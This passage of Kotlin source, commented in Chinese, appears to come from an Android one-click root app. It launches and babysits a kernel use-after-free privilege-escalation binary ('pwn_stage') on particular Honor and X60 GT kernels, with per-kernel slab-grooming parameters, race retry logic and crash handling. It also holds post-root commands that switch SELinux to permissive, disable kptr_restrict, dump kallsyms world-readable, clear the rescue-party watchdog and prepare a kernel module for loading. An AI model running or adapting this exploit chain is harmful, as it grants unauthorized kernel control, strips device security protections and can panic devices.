        // 复现 12-26 13:27 PWN_SUCCESS 的完整环境（behind=512/prefill=2048/groom=20ms）。
        fun agi240ScanEnv(phase: Int): String {
            val bsz = intArrayOf(512, 1024, 256, 1536, 64, 2048)[phase % 6]
            val p = intArrayOf(2560, 2304, 2816, 2176, 2944)[phase % 5]
            val g = intArrayOf(40, 25, 60, 30, 45)[phase % 5]
            return "env REBIRTH_SCAN=1 REBIRTH_TIMING=1 " +
                "KP_BEHIND_SIZE=$bsz REBIRTH_PREFILL_PLAIN=$p REBIRTH_GROOM_WAIT_MS=$g "
        }
        // X60 GT 10.0.0.175 (gfb0096ef85d2)：12-30 三轮实测结论：
        // 1) behind=512/2560/40（23s 内 ooo1=91、1 次 rmem=0 root=1）唯一打穿 UAF，
        //    但二次采样读回 2047B 全 0x42，即 'B' 哨兵(FULL_LEAK_AUX_B_SIZE=2048,
        //    skb data ~2752, kmalloc-4k) 抢占了 io_ring_ctx 的槽；
        // 2) behind=1024 门限命中率跌至 3%，behind=2048 更跌至 2%，均 0 次真命中，
        //    说明 behind 必须固定 512，不能靠放大 behind 对齐 slab。
        // 因此 pwn_stage_240cf_agi175 将 'B' 哨兵尺寸做成运行时 KP_AUX_B_SIZE，
        // 首轮缩到 1024 (skb data ~1728) 让哨兵离开 ring 所在 slab，重试轮换多档。
        val agi175Kernel = deviceInfo().kernel.contains("gfb0096ef85d2")
        fun agi175ScanEnv(phase: Int): String {
            val bsz = 512
            val auxB = intArrayOf(1024, 512, 1536, 256, 768, 2048)[phase % 6]
            val p = intArrayOf(2560, 2560, 2304, 2816, 2560, 2176)[phase % 6]
            val g = intArrayOf(40, 40, 25, 60, 45, 30)[phase % 6]
            return "env REBIRTH_SCAN=1 REBIRTH_TIMING=1 " +
                "KP_BEHIND_SIZE=$bsz KP_AUX_B_SIZE=$auxB " +
                "REBIRTH_PREFILL_PLAIN=$p REBIRTH_GROOM_WAIT_MS=$g "
        }
        fun startStage(env: String) {
            // 【坑】环境变量必须经 env 传给 setsid 启动的程序。直接写 `setsid REBIRTH_SCAN=1 ./pwn_stage`
            // 会让 setsid 把 "REBIRTH_SCAN=1" 当作可执行文件名，报 No such file 后什么都没跑。
            // 这里的 env 可能由全量扫描分支传入（已含 env），也可能由 QUARANTINE 定向重试分支传入
            // （只有 KEY=VALUE），统一补齐 env 前缀，避免重试分支再次踩坑。
            val finalEnv = if (env.trimStart().startsWith("env ")) env else "env $env"
            // 所有机型都清掉可能残留的 /data/local/tmp/pwn_opts（load_opts_file 用 setenv(...,1) 覆盖 env）
            val cleanOpts = "rm -f $DEV/pwn_opts; "
            exec("cd $DEV && $cleanOpts rm -f pwn_auto.log && (setsid ${finalEnv}./pwn_stage > pwn_auto.log 2>&1 < /dev/null &)", timeoutMs = 15_000)
            Thread.sleep(1500)
            val alive = execSafe("pgrep -x pwn_stage | head -1").trim()
            if (alive.isEmpty()) {
                val bootLog = execSafe("cat $DEV/pwn_auto.log 2>/dev/null").trim()
                killPwn()
                throw IllegalStateException(
                    "pwn_stage 启动失败" + if (bootLog.isNotEmpty()) "\n$bootLog" else ""
                )
            }
        }
        fun dumpDiagnostics(terminal: String) {
            if (!terminal.contains("STEP_ALL_FAILED") &&
                !terminal.contains("QUARANTINE") &&
                !terminal.contains("STAGEA_INVALID")) return
            val combos = execSafe("grep -a 'STEP SCAN combo=' $DEV/pwn_auto.log | tail -n 6").trim()
            val gates = execSafe("grep -aE 'RACEGATE|RACEPOST|RACETIME|RACELANE' $DEV/pwn_auto.log | tail -n 12").trim()
            // 全绿前置门限（usable_gate=1）与紧邻的 RACEPOST 配对：RACEGATE 后跟
            // RACETIME/RACELANE/（偶发 quarantine）/RACEPOST，用 -A5 取全再过滤，
            // 直接看到 pooo/rmem/bl/rme/root 的真实值，定位 post-gate 清零卡在哪一项。
            val gatePost = execSafe(
                "grep -a -A5 'RACEGATE .*ooo=1 vd=1 ps=1 pi=1 conn=1 lbv=1' $DEV/pwn_auto.log | " +
                "grep -aE 'RACEGATE|RACEPOST' | head -12"
            ).trim()
            val stageA = execSafe(
                "grep -aE 'STAGEA|STEPSCAN|STEPCRED|STEPRING|STEPTIMING|STAGEA_INVALID' $DEV/pwn_auto.log | tail -n 24"
            ).trim()
            // 全量汇总不被 tail 截断：96 轮里只要任一 bsize 档出现 PIPEHIT/非 'B' 读回/排空命中都能看到
            val altSummary = execSafe(
                "echo pipehit=\$(grep -ac 'STAGEA_PIPEHIT' $DEV/pwn_auto.log); " +
                "echo drainhit=\$(grep -ac 'STAGEA_DRAINHIT' $DEV/pwn_auto.log); " +
                "echo drainempty=\$(grep -ac 'STAGEA_DRAINEMPTY' $DEV/pwn_auto.log); " +
                "echo miss=\$(grep -ac 'STAGEA_MISS' $DEV/pwn_auto.log); " +
                "echo non_sentinel=\$(grep -a 'STAGEA_BATCH' $DEV/pwn_auto.log | grep -acv 'raw=0x0 work1=0x0'); " +
                "grep -aE 'STAGEA_PIPEHIT|STAGEA_DRAINHIT|STAGEA_DRAINEMPTY' $DEV/pwn_auto.log | head -6; " +
                "grep -a 'STAGEA_BATCH' $DEV/pwn_auto.log | grep -av 'raw=0x0 work1=0x0' | head -6; " +
                "grep -a 'STAGEA_MISS' $DEV/pwn_auto.log | awk '{print \$3, \$6}' | sort | uniq -c | head -12"
            ).trim()
            val stages = execSafe(
                "grep -aE 'STEPBINFO|STEPBAUX|STEPB2_GONE|STEPFCLONE|STEPSPRAY|STEPCAPS|STEPBTRIGGER|STEP attempt' $DEV/pwn_auto.log | tail -n 6"
            ).trim()
            // 关键门限统计：pi=1 / conn=1 各出现多少次，并抓一条 pi=1 的参数行。
            val piStat = execSafe(
                "echo total=\$(grep -ac 'RACEGATE ' $DEV/pwn_auto.log); " +
                "echo pi1=\$(grep -a 'RACEGATE ' $DEV/pwn_auto.log | grep -ac 'pi=1'); " +
                "echo conn1=\$(grep -a 'RACEGATE ' $DEV/pwn_auto.log | grep -ac 'conn=1'); " +
                "echo ooo1=\$(grep -a 'RACEGATE ' $DEV/pwn_auto.log | grep -ac 'ooo=1'); " +
                "grep -a 'RACEGATE ' $DEV/pwn_auto.log | grep -a 'pi=1' | head -1"
            ).trim()
            if (combos.isNotEmpty()) onProgress("扫描组合尾部:\n$combos")
            if (altSummary.isNotEmpty()) onProgress("Stage A 汇总:\n$altSummary")
            if (stageA.isNotEmpty()) onProgress("Stage A 采样:\n$stageA")
            if (gates.isNotEmpty()) onProgress("门限采样:\n$gates")
            if (gatePost.isNotEmpty()) onProgress("全绿门限配对:\n$gatePost")
            if (piStat.isNotEmpty()) onProgress("门限统计:\n$piStat")
            if (stages.isNotEmpty()) onProgress("阶段采样:\n$stages")
        }
        // 返回 true=成功；false=本阶段未命中；异常=启动失败/卡死/全量失败。
        fun runStage(
            env: String, label: String, timeoutMs: Long, stallLimitMs: Long, fatalOnMiss: Boolean,
            stageBBudgetMs: Long = 180_000L
        ): Boolean {
            onProgress(label)
            // 【2027-01-01 LGE 11:35 教训】D 态残留是竞态高频瞬态，SIGKILL 已送达即会自然退出；
            // 绝不因 pgrep 未清零而中止整轮提权（旧版抛异常会逼用户完整重启）。
            killPwn()
            startStage(env)
            var deadline = System.currentTimeMillis() + timeoutMs
            // 【坑 2026-12-20】旧版用"日志文件字节数是否增长"判断是否有进展。但 payload
            // 卡死时会在同一 attempt 上反复刷 STEP 行，文件大小持续增长，size 判据永远
            // 认为"还活着"→ 无限空转到系统 watchdog / 温度保护重启（X50 实测卡在 attempt
            // 53/88 反复刷 6 分半后整机重启）。改为看"最新进度行内容是否变化"：attempt 号
            // 或时序参数不变即判定卡死，配合全量扫描的硬时长上限，双保险。
            var lastProgress = ""
            var lastChange = System.currentTimeMillis()
            var stageStart = System.currentTimeMillis()
            // 【2026-12-22 ELI-AN00】是否曾读到过进度行。不能直接用 lastProgress.isNotEmpty()
            // 判断"是否已开始"：grep 偶发读不到日志时 latest 为空，若此时把 lastProgress 置空，
            // 停滞守卫 lastProgress.isNotEmpty() 会变 false，看门狗被静默禁用 → 无限"提权进行中"
            // 空转到 deadline（实测空转 2分39秒无任何诊断）。用独立标志，空读不清除已开始状态。
            var hasProgress = false
            // 【2026-12-20】attempt 号回绕检测：全量扫描表里 attempt 从大变小（如 103→1）
            // 说明扫描表跑完一轮。旧版把它当"进度变化"重置计时，继续空转第二轮第三轮；
            // 实测第一轮 attempt 101/102/103 每个卡 25 秒刷 8 次，回绕后又卡 1/2/3，
            // 4 分钟全耗在这上面。这里记录上一次 attempt 号，回绕时给出提示但不重启
            // （第二轮仍可能命中），主要用于日志可读性与停滞判断的重置。
            var lastAttempt = -1
            fun attemptOf(line: String): Int {
                val m = Regex("attempt=(\\d+)").find(line) ?: return -1
                return m.groupValues[1].toIntOrNull() ?: -1
            }
            // 5.15.180：首轮门限窗口打开但 0 次 rmem=0（全 rmem=1344 假阳性）时，
            // 自动重启并轮换 prefill/groom 相位重试一次，错开 slab 相位。
            var rmemZeroPhaseRetries = 0
            // 【2027-01-02 荣耀200 12GB 版】5.15.194 (gd1cdcc28f0f7) STEP_ALL_FAILED /
            // 超时且 0 次 rmem=0 时，轮换 REBIRTH_DELAYS 相位重试最多 2 次
            // （top8 组合不变，只对 0147/2364/0754 邻域换 delay 窗口）。
            var delay515PhaseRetries = 0
            // 【2026-12-21 PGT-AN10】Stage A 跑通后会进入第二个 attempt 准备 Stage B，
            // 这段准备过程没有任何进度行（pwn_stage 的 make_window_holder / aux 线程
            // 都不打印），旧看门狗按普通 20s 停滞直接 kill，把已拿到的 cred/slide 一起
            // 丢了。这里单独记住 Stage A 已就绪，放宽阈值并扩大进度行匹配范围。
            var stageAReady = false
            var stageAReadyAt = 0L
            while (true) {
                if (System.currentTimeMillis() >= deadline) {
                // 超时也抓一份门限统计与 Stage A 采样，否则日志只剩超时一行无从调参
                dumpDiagnostics("STEP_ALL_FAILED")
                val zeroRmemHits = runCatching {
                    execSafe("grep -ac 'RACEPOST .* rmem=0 ' $DEV/pwn_auto.log 2>/dev/null").trim().toIntOrNull() ?: 0
                }.getOrDefault(0)
                if (is515180 && rmemZeroPhaseRetries < 1 && zeroRmemHits == 0) {
                    rmemZeroPhaseRetries++
                    killPwn()
                    onProgress("全绿门限已达但 0 次 rmem=0（slab 相位假阳性），重启并轮换 prefill/groom 相位重试 $rmemZeroPhaseRetries/1…")
                    Thread.sleep(1500)
                    startStage(phase515180Env(rmemZeroPhaseRetries))
                    val t = System.currentTimeMillis()
                    stageStart = t
                    deadline = t + timeoutMs
                    lastProgress = ""
                    hasProgress = false
                    lastAttempt = -1
                    lastChange = t
                    stageAReady = false
                    stageAReadyAt = 0L
                    // deadline 已重置，继续新一轮
                    continue
                } else if (is515Default && !is515180 && delay515PhaseRetries < 2 && zeroRmemHits == 0) {
                    delay515PhaseRetries++
                    killPwn()
                    onProgress("5.15.194 竞态未命中且 0 次 rmem=0，轮换 delay 相位重试 $delay515PhaseRetries/2…")
                    Thread.sleep(1500)
                    startStage(phase515Env(delay515PhaseRetries))
                    val t = System.currentTimeMillis()
                    stageStart = t
                    deadline = t + timeoutMs
                    lastProgress = ""
                    hasProgress = false
                    lastAttempt = -1
                    lastChange = t
                    stageAReady = false
                    stageAReadyAt = 0L
                    continue
                } else {
                    killPwn()
                    if (fatalOnMiss) {
                        throw IllegalStateException("提权超时（${timeoutMs / 60_000} 分钟），建议重启后重试")
                    }
                    return false
                }
                }
                val terminal = execSafe(
                    "grep -aE 'PWN_SUCCESS|PWN_FAILED|STEP_ALL_FAILED|QUARANTINE|STAGEA_INVALID' $DEV/pwn_auto.log | tail -1"
                ).trim()
                if (terminal.contains("PWN_SUCCESS")) {
                    onProgress("提权成功 PWN_SUCCESS")
                    return true
                }
                if (terminal.isNotEmpty()) {
                    // 【2027-01-02 253 份日志交叉统计】「QUARANTINE 自动重试 × SIGKILL」
                    // 组合 0 例成功 / 9 例异常重启；且 90GT 16/16、LGE 成功日志均为 0 次重试。
                    // QUARANTINE 进程故意保留悬挂 skb / 损坏 io_ring_ctx 等危险描述符，
                    // 同一次开机内反复 SIGKILL + 重扫只会触发 panic，不会提高成功率。
                    // 这里只切断「QUARANTINE 后 kill+重试」这一高危路径，保留全局
                    // killPwn SIGKILL（[1/7] 与常规超时清理仍可靠，90GT 不受影响）。
                    if (terminal.contains("QUARANTINE")) {
                        onProgress("本轮终止：$terminal")
                        dumpDiagnostics(terminal)
                        // 详细原因已由上方 onProgress("本轮终止：$terminal") 落在日志里，
                        // 异常消息保持简短，供主页 Tips 与日志文件名使用（QUARANTINE / STEP_ALL_FAILED 风格）
                        throw IllegalStateException(
                            "QUARANTINE：竞态进入危险隔离态，请完整断电重启后再试"
                        )
                    }
                    // 5.15.194 跑完 top8 仍 STEP_ALL_FAILED 且 0 次 rmem=0（荣耀200 12GB 版模式），
                    // 轮换 REBIRTH_DELAYS 邻域再扫，避免全绿门限 1344 假阳性空耗。
                    if (is515Default && !is515180 && terminal.contains("STEP_ALL_FAILED") &&
                        delay515PhaseRetries < 2
                    ) {
                        val zeroRmemHits = runCatching {
                            execSafe("grep -ac 'RACEPOST .* rmem=0 ' $DEV/pwn_auto.log 2>/dev/null")
                                .trim().toIntOrNull() ?: 0
                        }.getOrDefault(0)
                        if (zeroRmemHits == 0) {
                            delay515PhaseRetries++
                            dumpDiagnostics(terminal)
                            killPwn()
                            onProgress("5.15.194 STEP_ALL_FAILED 且 0 次 rmem=0，轮换 delay 相位重试 $delay515PhaseRetries/2…")
                            Thread.sleep(1500)
                            startStage(phase515Env(delay515PhaseRetries))
                            val t = System.currentTimeMillis()
                            stageStart = t
                            deadline = t + timeoutMs
                            lastProgress = ""
                            hasProgress = false
                            lastAttempt = -1
                            lastChange = t
                            stageAReady = false
                            stageAReadyAt = 0L
                            continue
                        }
                    }
                    killPwn()
                    onProgress("本轮终止：$terminal")
                    dumpDiagnostics(terminal)
                    if (fatalOnMiss) throw IllegalStateException(terminal)
                    return false
                }
                val stageAMark = execSafe("grep -aE 'STAGEA_READY' $DEV/pwn_auto.log | tail -1").trim()
                if (stageAMark.isNotEmpty() && !stageAReady) {
                    stageAReady = true
                    stageAReadyAt = System.currentTimeMillis()
                    // Stage A 一旦就绪，把总 deadline 顺延到覆盖完整 Stage B 独立预算：
                    // X60 GT 实测 Stage A 3m21s 才命中，旧逻辑 Stage B 只跑了 40s 就被
                    // 4 分钟总超时杀掉（尽管独立预算是 180s）。
                    deadline = maxOf(deadline, stageAReadyAt + stageBBudgetMs + 15_000L)
                    onProgress("Stage A 已完成（root=1，cred/sqes/slide 已拿到），等待 Stage B 二次竞态…")
                    lastChange = stageAReadyAt
                }
                // 【2026-12-25】按 boot_id 统计 121 份日志：Stage A 成功后同 boot 内 0 例翻盘，
                // 全部成功案例的 Stage A→PWN 最长 3m02s（多数 3~30s）。
                // 因此 Stage A 就绪后给 Stage B 单独 180s 预算，无终态标记也直接中止，
                // 不再空耗到 4/8 分钟总超时；QUARANTINE/PWN_FAILED/STAGEA_INVALID 则更早立即终止。
                if (stageAReady && stageAReadyAt > 0L &&
                    System.currentTimeMillis() - stageAReadyAt > stageBBudgetMs
                ) {
                    killPwn()
                    onProgress("二次竞态失效：Stage A 已就绪但 Stage B 超过 ${stageBBudgetMs / 60_000} 分钟未命中")
                    dumpDiagnostics("STAGEB_TIMEOUT")
                    throw IllegalStateException(
                        "二次竞态失效（Stage A 已就绪但 Stage B 超过 ${stageBBudgetMs / 60_000} 分钟未命中），请完整重启后重试"
                    )
                }
                val latest = execSafe(
                    "grep -aE 'STEP SCAN|STAGEA_OPTS|STEP attempt|STEP_ROOT|STAGEA|STEPB|STEPCAPS' $DEV/pwn_auto.log | tail -1"
                ).trim()
                // 【2026-12-22】latest 为空（grep 偶发读不到日志 / Shizuku 远程进程高负载失败）
                // 时绝不能覆盖 lastProgress 或重置 lastChange：否则停滞守卫被绕过，看门狗失效。
                // 保留上一次有效进度行，让停滞计时继续走，超时后正常 kill + 抓 wchan 诊断。
                if (latest.isNotEmpty() && latest != lastProgress) {
                    val a = attemptOf(latest)
                    if (a > 0 && lastAttempt > 0 && a < lastAttempt) {
                        // attempt 号回绕（如 103→1）：payload 每组 CPU 组合内部 attempt 从 0 重新编号，
                        // 说明切换到下一组 CPU 组合（不是整个 32 组合扫描表跑完）。
                        onProgress("切换下一组 CPU 组合（attempt $lastAttempt→$a）…")
                    }
                    if (a > 0) lastAttempt = a
                    lastProgress = latest
                    hasProgress = true
                    lastChange = System.currentTimeMillis()
                }
                // Stage A 已就绪时放宽到 60 秒：这段在准备 Stage B 的 holder / aux，
                // 不打印进度行，20 秒误杀会丢掉整条链最难的成果。
                val effectiveStallMs = if (stageAReady) 60_000L else stallLimitMs
                // 停滞条件二选一：
                // (a) 曾读到进度，但 latest 长时间不变（含 latest 空读→计时继续，不再被绕过）；
                // (b) 始终没读到任何进度行（grep 持续失败），启动 30s 后也要诊断终止，
                //     避免 hasProgress=false 时看门狗同样失效、空转到 deadline。
                val stalled = (hasProgress && System.currentTimeMillis() - lastChange > effectiveStallMs) ||
                        (!hasProgress && System.currentTimeMillis() - stageStart > 30_000L)
                if (stalled) {
                    killPwn()
                    val tail = execSafe("tail -n 30 $DEV/pwn_auto.log 2>/dev/null").trim()
                    // 抓线程等待点：不需要重编 payload 就能定位卡在 accept / futex / race 的哪一步。
                    val wchan = execSafe(
                        "P=${'$'}(pgrep -x pwn_stage | head -1); " +
                            "[ -z \"${'$'}P\" ] && echo NO_PWN || " +
                            "(echo pid=${'$'}P; cat /proc/${'$'}P/wchan 2>/dev/null; echo; " +
                            "for t in /proc/${'$'}P/task/*/wchan; do echo -n \"${'$'}t=\"; " +
                            "cat ${'$'}t 2>/dev/null; echo; done)"
                    ).trim()
                    onProgress("进度停滞诊断:\n$tail\n--- 线程等待点 ---\n$wchan")
                    throw IllegalStateException(
                        (if (stageAReady)
                            "已进入 Stage A（root=1，cred/sqes/slide 已拿到）但 Stage B 未推进"
                        else if (!hasProgress)
                            "启动 30 秒仍未读到任何进度行（日志读取失败或 pwn_stage 未产出）"
                        else "提权进度停滞超过 ${effectiveStallMs / 1000} 秒") +
                            "（停在 ${lastProgress.ifEmpty { "<无进度行>" }}），已终止，避免卡死导致重启" +
                        if (tail.isNotEmpty()) "\n--- pwn_auto.log 尾部 ---\n$tail" else ""
                    )
                }
                onProgress(latest.ifEmpty { "提权进行中…" })
                Thread.sleep(3000)
            }
        }

        // 【2026-12-25 按 121 份日志统一统计】40 份完整成功中最慢 4m05s（AMM 12-21，
        // Stage A 1m03s + Stage B 3m02s），中位 54s；8 分钟档历史上 3 次全部超时失败。
        // 故放宽档从 8 分钟缩到 5 分钟（覆盖 40/40 全部成功），常规档保持 4 分钟；
        // 再叠加 Stage A 就绪后 Stage B 180s 独立预算（见 runStage），二次偶发失效直接中止，
        // 不再空耗到总超时。终态标记 QUARANTINE / PWN_FAILED / STEP_ALL_FAILED / STAGEA_INVALID
        // 已走立即 killPwn()，'0x4242...' 全 'B' 哨兵不再拖成 4/8 分钟超时。
        val extraTimeout = slowSoc || deviceInfo().kernel.contains("gd1cdcc28f0f7") ||
            agi240Kernel
        val exploitTimeoutMs = if (extraTimeout) 5 * 60 * 1000L else 4 * 60 * 1000L
        when {
            slowSoc -> runStage(
                slowScanEnv(0),
                "启动 pwn_stage（三簇平台全量扫描 + prefill=2560/groom=40ms + 相位轮换）…",
                exploitTimeoutMs, 25_000L, fatalOnMiss = true, stageBBudgetMs = 240_000L
            )
            agi175Kernel -> runStage(
                agi175ScanEnv(0),
                "启动 pwn_stage（X60 GT 10.0.0.175 全量扫描 + behind=512 / KP_AUX_B_SIZE=1024）…",
                exploitTimeoutMs, 25_000L, fatalOnMiss = true, stageBBudgetMs = 240_000L
            )
            agi240Kernel -> {
                val fb = if (deviceInfo().kernel.contains("g240cf8782771"))
                    agi240StageARebootFallback() else null
                val env0 = agi240ScanEnv(0)
                val (env, label) = if (fb != null) {
                    val (last, next) = fb
                    logSink?.invoke("AGI240_STAGEA_REBOOT_FALLBACK: 上次 behind=$last 时 Stage A 命中后异常中断，本轮换 behind=$next")
                    env0.replace("KP_BEHIND_SIZE=512", "KP_BEHIND_SIZE=$next") to
                        "启动 pwn_stage（X60 GT 10.0.0.200 异常中断兜底：behind $last→$next）…"
                } else {
                    env0 to "启动 pwn_stage（X60 GT 全量扫描 + Stage B 表头重扫/独立 4 分钟预算）…"
                }
                // 【2027-01-02】崩溃组合跳过：上次启动无终态（竞态中直接 panic）时，
                // 取 pwn_prev.log 最后一条 STEP attempt 的 cpus 作为崩溃组合，
                // 通过 REBIRTH_SKIP_COMBOS 让 payload 本轮跳过该组合（fork 的
                // crash-combo memory 思路：其他组合先跑，不在同一崩点反复硬重启）。
                val crashCombo = agi240CrashComboSkip()
                val finalEnv = if (crashCombo != null) {
                    logSink?.invoke("AGI240_CRASH_COMBO_SKIP: 上次无终态崩溃于 combo=$crashCombo，本轮跳过该组合")
                    "$env REBIRTH_SKIP_COMBOS=$crashCombo "
                } else env
                runStage(finalEnv, label, exploitTimeoutMs, 25_000L, fatalOnMiss = true, stageBBudgetMs = 240_000L)
            }
            else -> runStage(
                "env REBIRTH_SCAN=1 REBIRTH_TIMING=1 ",
                "启动 pwn_stage（自动适配 CPU 组合，成功组合已前置）…",
                // 【2026-12-26 ELI-AN00 22:50】开机负载 30.59 时单条 attempt 偶发卡 21s，
                // 旧 20s 停滞阈值在跑满全量扫描前就误杀；放宽到 30s，仍受总超时兜底。
                exploitTimeoutMs, 30_000L, fatalOnMiss = true
            )
        }
    }

    /**
     * 【2027-01-02 X60GT 崩溃组合跳过】pwn_prev.log 无终态（PWN_SUCCESS/PWN_FAILED/
     * STEP_ALL_FAILED/QUARANTINE/STAGEA_INVALID 均无，即内核在竞态中直接 panic 硬重启）
     * 且末尾停在某条 `STEP attempt=... cpus old=A morph=B v=C q=D` 上时，
     * 返回 "A,B,C,D" 供本轮 REBIRTH_SKIP_COMBOS 跳过该组合。有终态时返回 null。
     */
    private fun agi240CrashComboSkip(): String? {
        val txt = runCatching {
            execSafe("tail -n 8 $DEV/pwn_prev.log 2>/dev/null").trim()
        }.getOrDefault("")
        if (txt.isEmpty()) return null
        if (txt.contains("PWN_SUCCESS") || txt.contains("PWN_FAILED") ||
            txt.contains("STEP_ALL_FAILED") || txt.contains("QUARANTINE") ||
            txt.contains("STAGEA_INVALID")
        ) return null
        val m = txt.lineSequence()
            .filter { it.contains("STEP attempt=") && it.contains("cpus old=") }
            .lastOrNull()
            ?.let { Regex("cpus old=(\\d+) morph=(\\d+) v=(\\d+) q=(\\d+)").find(it) }
            ?: return null
        return "${m.groupValues[1]},${m.groupValues[2]},${m.groupValues[3]},${m.groupValues[4]}"
    }

    /**
     * X60 GT 10.0.0.200 (g240cf8782771) 保守兜底：
     * 仅当上一次 pwn_prev.log 出现 "STEP_ROOT ... stage=1"（Stage A 已真命中）且无
     * PWN_SUCCESS / PWN_FAILED / STEP_ALL_FAILED / QUARANTINE / STAGEA_INVALID 终态
     * （即 Stage A 命中后在构造/读回阶段触发内核 panic 硬重启），才返回
     * (lastBehind, nextBehind)，供首轮仅替换 KP_BEHIND_SIZE 一档；
     * 12-26 成功版本的默认 512/2560/40 首轮相位与二进制均不改动。
     */
    fun agi240StageARebootFallback(): Pair<Int, Int>? {
        val txt = runCatching {
            execSafe(
                "grep -aE 'STAGEA_BEHIND|STEP_ROOT|PWN_SUCCESS|PWN_FAILED|" +
                    "STEP_ALL_FAILED|QUARANTINE|STAGEA_INVALID' $DEV/pwn_prev.log 2>/dev/null"
            ).trim()
        }.getOrDefault("")
        if (!txt.contains("STEP_ROOT") || !txt.contains("stage=1")) return null
        if (txt.contains("PWN_SUCCESS") || txt.contains("PWN_FAILED") ||
            txt.contains("STEP_ALL_FAILED") || txt.contains("QUARANTINE") ||
            txt.contains("STAGEA_INVALID")
        ) return null
        val last = txt.lineSequence().mapNotNull {
            Regex("STAGEA_BEHIND size=(\\d+)").find(it)?.groupValues?.get(1)?.toIntOrNull()
        }.lastOrNull() ?: return null
        val seq = intArrayOf(512, 1024, 256, 1536, 64, 2048)
        val idx = seq.indexOf(last)
        val next = if (idx >= 0) seq[(idx + 1) % seq.size] else 1024
        return last to next
    }

    /**
     * 删除 rescue-party 的看门狗计数，成功返回 WATCHDOG_CLEARED。
     * 优先走 14444 root socket，失败再退回 su；删不掉就抛固定文案，
     * UI 据此弹 Root 授权引导，并且不会继续软重启 / 修复 LSP。
     */
    fun clearWatchdog(): Result<String> = runCatching {
        val script = """
            rm -f $WATCHDOG_MITIGATION 2>/dev/null
            if [ -e $WATCHDOG_MITIGATION ]; then
                echo "WATCHDOG_STILL_EXISTS"
            else
                echo "WATCHDOG_CLEARED"
            fi
        """.trimIndent()
        val primary = runCatching { rootExec(script, 10_000) }.getOrNull()
        val primaryOut = primary?.let { (it.stdout + "\n" + it.stderr).trim() }.orEmpty()
        if (primaryOut.contains("WATCHDOG_CLEARED")) return@runCatching primaryOut
        val viaSu = runCatching { execSu(script, 10_000) }.getOrNull()
        val suOut = viaSu?.let { (it.stdout + "\n" + it.stderr).trim() }.orEmpty()
        val combined = listOf(primaryOut, suOut).filter { it.isNotBlank() }.joinToString("\n")
        if (combined.contains("WATCHDOG_CLEARED")) return@runCatching combined
        throw IllegalStateException(WATCHDOG_NEED_ROOT)
    }

    /**
     * 临时 Root 成功后的收尾：删除 /metadata/watchdog/mitigation_count.txt，
     * 避免 rescue-party 计数干扰重启；并按 magic-v2 方式把 SELinux 恢复回 Enforcing、
     * 输出网络与 tcontext=unlabeled 自检结果（自检失败不影响 Root 成功状态）。
     */
    fun postRootCleanup(enforce: Boolean = true): Result<String> {
        val wd = clearWatchdog()
        val selinuxOut = runCatching { restoreSelinuxEnforcing(enforce) }
            .getOrElse { "SELINUX_RESTORE_ERR: ${it.message}" }
        return wd.map { w -> (w.trimEnd() + "\n" + selinuxOut).trim() }
    }

    /**
     * 设置页实时切换 SELinux 模式。
     * 注意：一旦进入 Enforcing，Honor/KernelSU 内核可能锁定 setenforce 0（EINVAL），
     * 此时返回失败由 UI 提示「下次一键 Root 后生效」（pwn_stage 提权窗口仍可置 Permissive）。
     */
    fun applySelinuxMode(enforce: Boolean): Result<String> = runCatching {
        val cmd = if (enforce) {
            "setenforce 1 2>/dev/null; echo 1 > /sys/fs/selinux/enforce 2>/dev/null; getenforce"
        } else {
            "setenforce 0 2>/dev/null; echo 0 > /sys/fs/selinux/enforce 2>/dev/null; getenforce"
        }
        val r = execSu(cmd, 8_000)
        val state = r.stdout.trim().ifEmpty { "Unknown" }
        val want = if (enforce) "Enforcing" else "Permissive"
        if (state != want) {
            throw IllegalStateException("当前 SELinux: $state，内核已锁定，下次一键 Root 后生效")
        }
        state
    }

    /** root 下 dump 本次 kallsyms，并回传内容给 App（用于 host 侧或打包的 ko_patch） */
    fun dumpKallsyms(): Result<String> = runCatching {
        val rc = rootExec("echo 0 > /proc/sys/kernel/kptr_restrict; cat /proc/kallsyms > $KS; chmod 666 $KS")
        if (rc.exitCode != 0) throw IllegalStateException("dump kallsyms failed")
        execSafe("wc -l $KS")
    }

    /**
     * 读取上次开机的内核崩溃现场（pstore/ramoops 或 last_kmsg）。
     * 【2026-12-23】6/7 加载 ko 若触发内核 panic 会整机重启，重启后 dmesg 已清空；
     * ramoops 里的 console-ramoops 保留上一次 panic/oops 的关键行，提权成功后可读。
     */
    fun dumpLastCrash(): String {
        val cmd = "echo \"PSTORE_DIR=$(ls -ld /sys/fs/pstore 2>&1 | head -1)\"; " +
            "echo \"PSTORE_FILES=$(ls -1 /sys/fs/pstore 2>/dev/null | tr '\\n' ' ')\"; " +
            "for f in /sys/fs/pstore/console-ramoops* /sys/fs/pstore/dmesg-ramoops* /proc/last_kmsg; do " +
            "[ -r \"\$f\" ] && { echo \"=== \$f ===\"; grep -iE 'panic|Oops|BUG|kernelsu|Unable to handle|pc :|Call trace|Internal error' \"\$f\" | tail -40; }; done 2>/dev/null"
        return rootExec(cmd).stdout.trim()
    }

    /**
     * 读取上一次 3/7 运行残留的 pwn_auto.log（releaseAssets 在删除前备份为 pwn_prev.log）。
     * 若上次没有正常终态（PWN_SUCCESS / STEP_ALL_FAILED / PWN_FAILED），说明进程被重启打断，
     * 返回其尾部行，便于确认重启前是否已走到 STEP_ROOT stage=2 / STEPFPREFILL / STEPSPRAY / STEPBTRIGGER。
     */
    fun readPrevPwnLog(maxLines: Int = 40): String {
        val cmd = "if [ -s $DEV/pwn_prev.log ] && " +
            "! grep -aqE 'PWN_SUCCESS|STEP_ALL_FAILED|PWN_FAILED' $DEV/pwn_prev.log; then " +
            "echo \"PREV_ABNORMAL lines=$(wc -l < $DEV/pwn_prev.log)\"; " +
            "tail -n $maxLines $DEV/pwn_prev.log; fi"
        return runCatching { exec(cmd, 8_000) }.getOrNull()?.stdout?.trim().orEmpty()
    }

    /**
     * 调用 ko_patch（在 root shell 里执行，需要读写 ko 文件）。
     * uapi 取当前已安装管理器的 UAPI 版本（4/5/6/7），让 ko 的 get_info 上报值和管理器一致，
     * 避免 3.3.2 报“请更新内核”、3.3.1 报“需要更新管理器”这类 UAPI 不匹配。
     *
     * 【2026-12-29 issue #5】ko_patch 对仍然缺失的 UND 符号只打印 unresolved=N 并照常 exit=0，
     * 旧逻辑因此把 [5/7] 标成 OK 并继续 [6/7] insmod，最终只看到 insmod 的
     * "failed to load ... No such file or directory"（实为内核 -ENOENT / Unknown symbol），
     * 与第 3 步竞态无关却容易被误导成“重启再试”。这里把 unresolved 解析出来交给调用方拦截。
     */
    data class KoPatchResult(
        val log: String,
        val unresolvedCount: Int,
        val unresolvedNames: List<String>
    )

